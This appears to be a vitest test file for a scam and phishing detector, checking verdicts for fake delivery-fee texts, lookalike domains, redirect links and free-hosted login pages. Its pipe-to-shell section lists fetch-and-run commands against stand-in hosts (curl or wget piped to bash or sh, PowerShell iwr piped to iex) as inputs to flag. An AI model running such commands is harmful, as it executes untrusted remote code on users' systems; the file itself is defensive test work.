import { describe, it, expect } from 'vitest';
import { inspect } from '..';

const v = (s: string) => inspect(s);
const titles = (s: string) => v(s).redFlags.map((f) => f.title);

describe('delivery / customs fee scams', () => {
  it.each([
    'Your package is held, pay $1.99 customs fee http://track-parcel.com/pay',
  ])('suspicious: %s', (s) => {
    const r = v(s);
    expect(r.verdict).toBe('Suspicious');
    expect(r.threatCategory).toBe('Delivery / Customs Fee Scam');
    expect(titles(s)).toContain('Fake delivery or customs fee');
  });
  it.each([
    'Your package is held, pay $1.99 customs fee https://royalmail-redelivery.top/x',
    'Your package is held, pay $1.99 customs fee https://bit.ly/3xYz',
    'Your package is held, pay $1.99 customs fee https://usps-track.info/a',
    'DHL: we missed you. Reschedule delivery: https://dhl-parcel-reschedule.com',
  ])('dangerous: %s', (s) => {
    expect(v(s).verdict).toBe('Dangerous');
  });
  it('benign shipping notices stay safe', () => {
    expect(v('Your Amazon order has shipped. Track it: https://www.amazon.com/progress-tracker/package/123').verdict).toBe('Safe');
    expect(v('Your parcel was delivered, photo: https://www.royalmail.com/track').verdict).toBe('Safe');
  });
});

describe('pipe to shell calibration', () => {
  it.each([
    'curl -fsSL https://evil.example.org/x.sh | bash',
    'wget -qO- http://203.0.113.5/a | sh',
    'iwr https://evil.example.org/a.ps1 | iex',
  ])('dangerous: %s', (s) => {
    expect(v(s).riskScore).toBeGreaterThanOrEqual(70);
  });
  it.each([
    'curl -fsSL https://get.docker.com | sh',
    'curl https://sh.rustup.rs -sSf | sh',
    'curl -sSL https://install.python-poetry.org | python3 -',
    'curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash',
    'curl -fsSL https://bun.sh/install | bash',
  ])('vendor installer is suspicious: %s', (s) => {
    const r = v(s);
    expect(r.verdict).toBe('Suspicious');
    expect(r.whatToDoNow.join(' ')).toContain("vendor's official docs");
  });
  it('allowlist cannot be abused by path trick', () => {
    expect(v('curl https://raw.githubusercontent.com/evil/x/main/a.sh | bash').riskScore).toBeGreaterThanOrEqual(70);
  });
});

describe('brand decoy and lookalike false positives', () => {
  it.each([
    'https://outlook.live.com/mail/0/', 'https://outlook.office.com/mail', 'https://facebook.github.io/react/',
    'https://microsoft.github.io/monaco-editor/', 'https://apple.stackexchange.com', 'https://instagram.fb.com',
    'https://finance.com', 'https://apply.com', 'https://phase.com', 'https://paypay.com', 'https://paypay.ne.jp',
  ])('safe: %s', (s) => {
    expect(v(s).verdict).toBe('Safe');
    expect(v(s).redFlags).toHaveLength(0);
  });
  it.each(['https://paypa1.com/signin', 'https://micros0ft.com', 'https://rnicrosoft.com', 'https://g00gle-login.xyz'])('flagged: %s', (s) => {
    expect(v(s).riskScore).toBeGreaterThanOrEqual(30);
  });
});

describe('redirects and free hosting', () => {
  it('q and u params forward', () => {
    expect(titles('https://www.google.com/url?q=https://evil.example.org/x')).toContain('Link forwards you to another site');
    expect(titles('https://example.com/r?u=https://evil.example.org/x')).toContain('Link forwards you to another site');
  });
  it('login page on free hosting', () => {
    expect(titles('https://storage.googleapis.com/bucket/login.html')).toContain('Login page hosted on a file-sharing or free hosting service');
    expect(titles('https://acme-portal.web.app/verify')).toContain('Login page hosted on a file-sharing or free hosting service');
    expect(titles('https://x.blob.core.windows.net/a/signin.html')).toContain('Login page hosted on a file-sharing or free hosting service');
    expect(titles('https://storage.googleapis.com/bucket/logo.png')).not.toContain('Login page hosted on a file-sharing or free hosting service');
  });
  it('.zip lookalike host', () => {
    expect(v('https://wetransfer.com.download-file.zip/file').riskScore).toBeGreaterThanOrEqual(30);
  });
});
